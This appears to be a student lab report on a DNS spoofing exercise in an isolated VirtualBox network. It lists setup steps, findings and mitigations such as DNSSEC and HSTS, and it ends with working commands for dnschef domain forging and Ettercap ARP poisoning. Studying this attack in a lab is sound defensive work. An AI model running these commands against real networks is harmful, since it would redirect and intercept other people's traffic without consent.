# DNS Spoofing Lab Report

## Objective
Simulate a DNS spoofing attack in an isolated lab environment to understand DNS-based attacks and mitigations.

## Topology
- Attacker (Kali): 192.168.56.10
- Victim (Ubuntu/Windows): 192.168.56.20
- Network: VirtualBox internal network `intnet-spoof`

## Steps performed
1. Created internal VirtualBox network and 2 VMs (attacker/victim).
2. Started a simple HTTP server on attacker serving `fake-site/index.html`.
3. Ran DNSChef on attacker to return `192.168.56.10` for `example.com`.
4. Performed ARP poisoning using Ettercap to intercept victim DNS queries (or set victim DNS to attacker IP).
5. Opened `http://example.com` on victim and observed the fake page.

## Evidence (add screenshots to the `screenshots/` folder)
- VirtualBox network settings
- Attacker: http.server running
- Attacker: dnschef running
- Ettercap poisoning screen
- Wireshark/tcpdump capture of DNS query + response
- Victim browser showing fake page

## Findings
- DNS spoofing can redirect users to attacker-controlled hosts.
- If forged records are cached by a resolver, the impact scales until TTL expiry.
- TLS (HTTPS) helps protect end-users if certificates are validated and HSTS is used.

## Mitigations
- Deploy DNSSEC for signed responses.
- Use DoH/DoT to encrypt DNS.
- Enforce HTTPS and certificate validation (HSTS, certificate pinning where appropriate).
- Monitor network for ARP poisoning and use secure network segmentation.

## Commands used (examples)
- `sudo python3 -m http.server 80`
- `sudo dnschef --interface 192.168.56.10 --fakeip 192.168.56.10 --fakedomains example.com`
- `echo 1 | sudo tee /proc/sys/net/ipv4/ip_forward`
- `sudo ettercap -T -q -M arp:remote /192.168.56.20/ /192.168.56.1/`
- `sudo tcpdump -i eth0 -n udp port 53 -w dns.pcap`
